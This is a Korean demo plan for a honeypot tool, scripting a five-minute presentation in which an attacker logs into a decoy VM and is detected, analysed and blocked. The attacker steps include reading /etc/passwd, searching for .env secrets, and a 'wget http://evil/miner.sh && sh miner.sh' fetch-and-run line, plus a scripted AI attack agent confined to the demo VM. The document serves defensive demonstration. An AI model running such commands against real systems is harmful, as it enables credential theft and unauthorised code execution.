# 15. 허니팟 시연 시나리오

## 환경
Ubuntu 24.04 VM 1대 (또는 Docker: sshd + haetaed + trap). 공격자는 같은 머신 또는 다른 터미널.

## 시나리오 (발표 5분)
| # | 장면 | 보여줄 것 |
|---|---|---|
| 1 | 대시보드 켜둔 상태에서 `ssh backup@vm` (사람 공격자) | 실시간으로 세션 등장 |
| 2 | `ls -la`, `cat /etc/passwd`, `find / -name "*.env"` | C 흉내 vs LLM 생성 출력, `--trace`로 opendir/lstat |
| 3 | `cat app/.env` → 비번 획득, `sudo -l` 비번 입력 | 미끼·카나리, sudo_pw 이벤트 |
| 4 | `wget http://evil/miner.sh && sh miner.sh` | 실제 무변화, 다운로드 IOC |
| 5 | **AI 공격 에이전트** 스크립트 접속 (사전 녹화 가능) | 판별 문구 반응, 일정한 간격 → 🤖 배지 |
| 6 | `haetae> 오늘 들어온 공격자 분석해줘` | ATT&CK 단계, AI 판정, IOC, FIX |
| 7 | `block-ip` 승인 | 재접속 차단 |

- AI 공격자는 **자기 VM 안에서만** 실행하는 간단한 스크립트(llm_helper로 다음 명령을 고르는 C 프로그램 또는 Codex)로 재현. 외부 대상 공격 금지.
- `make trap-demo`: 미끼 템플릿·프로필 설치, 미끼 계정 생성, 데몬 시작.
